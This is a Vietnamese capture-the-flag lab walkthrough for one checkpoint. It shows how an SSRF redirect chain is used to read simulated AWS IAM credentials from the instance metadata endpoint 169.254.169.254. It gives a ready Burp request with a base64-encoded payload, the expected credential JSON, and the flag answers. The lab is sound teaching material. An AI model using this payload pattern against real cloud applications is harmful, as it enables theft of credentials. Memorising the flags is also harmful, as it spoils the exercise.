# CP4: Dùng role từ CP3 để đọc credential trong IMDS

## 1. Mục tiêu Kỹ thuật

Ở CP3, chúng ta đã dùng redirect loop và diagnostic state để đọc được nội dung của thư mục:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Kết quả trả về là tên role/cờ:

```text
FLAG{imds_role_discovery_via_redirect_state}
```

Trong CP4, ta dùng chính role này làm phần path tiếp theo của IMDS để đọc bộ credential giả lập:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/FLAG{imds_role_discovery_via_redirect_state}
```

Mục tiêu cuối cùng là tìm cờ nằm trong trường `SecretAccessKey`.

---

## 2. Ý tưởng Khai thác

IMDS credential flow thường có 2 bước:

1. Truy cập thư mục `security-credentials/` để lấy tên IAM role.
2. Truy cập `security-credentials/<role-name>` để lấy credential tạm thời của role đó.

Ở lab này, role name đã được nhúng dưới dạng flag trong CP3. Vì URL đích có ký tự `{` và `}`, ta không đưa trực tiếp vào `return_url`; thay vào đó tiếp tục mã hóa toàn bộ target bằng Base64 URL-safe rồi để `redirect-server` giải mã ở hop cuối.

> [!IMPORTANT]
> Vẫn giữ `stopAt=7` để chuỗi redirect đi qua status `305`, kích hoạt diagnostic state trước khi chạm IMDS. Nếu không có diagnostic state, ứng dụng có thể fetch được credential ở server-side nhưng client chỉ thấy lỗi chung.

---

## 3. Chuẩn bị Payload

### Bước 1: Xác định target credential endpoint

Target đầy đủ:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/FLAG{imds_role_discovery_via_redirect_state}
```

Base64 URL-safe tương ứng:

```text
aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy9GTEFHe2ltZHNfcm9sZV9kaXNjb3ZlcnlfdmlhX3JlZGlyZWN0X3N0YXRlfQ
```

### Bước 2: Giữ chuỗi redirect trong giới hạn

Từ CP2:

```text
MAXREDIRS = 12
```

Payload CP4 vẫn dùng:

```text
stopAt=7
```

Giá trị này đủ để kích hoạt diagnostic state và vẫn nhỏ hơn giới hạn redirect của victim.

---

## 4. Thực hiện trên Burp Suite

### Bước 1: Gửi request qua Repeater

Dán request sau vào **Repeater** và bấm **Send**:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy9GTEFHe2ltZHNfcm9sZV9kaXNjb3ZlcnlfdmlhX3JlZGlyZWN0X3N0YXRlfQ%26stopAt%3D7 HTTP/1.1
Host: localhost:5003
Connection: close
```

### Bước 2: Kiểm tra JSON credential trong diagnostic chain

Response mong đợi vẫn là diagnostic report:

```http
HTTP/1.1 502 Bad Gateway
Content-Type: application/json; charset=utf-8

{
  "ok": false,
  "error": "upstream diagnostic report",
  "reason": "undefined redirect transition",
  "chain": [...]
}
```

Trong entry cuối của `chain`, body sẽ chứa JSON credential:

```json
{
  "Code": "Success",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ec2datasynckey",
  "SecretAccessKey": "FLAG{imds_secret_access_key_leaked}",
  "Token": "FakeSessionToken//lab03/ssrf-redirect-loop"
}
```

---

## 5. Kết quả Phân tích

Trong Burp, dùng **Search** trong response với các từ khóa:

```text
SecretAccessKey
FLAG{
```

Kết quả cần thu được:

```text
FLAG{imds_secret_access_key_leaked}
```

**Kết luận:** CP4 hoàn tất bước leo thang từ role discovery sang credential leak. Kẻ tấn công không chỉ biết tên role trong `security-credentials/`, mà còn đọc được credential giả lập của role đó thông qua diagnostic chain.

> [!NOTE]
> Nếu IMDS mock trả `404`, thường là do target path bị encode sai hoặc thiếu ký tự `{}` trong role name. Hãy dùng payload đã mã hóa sẵn ở trên để tránh Burp tự diễn giải sai phần path.
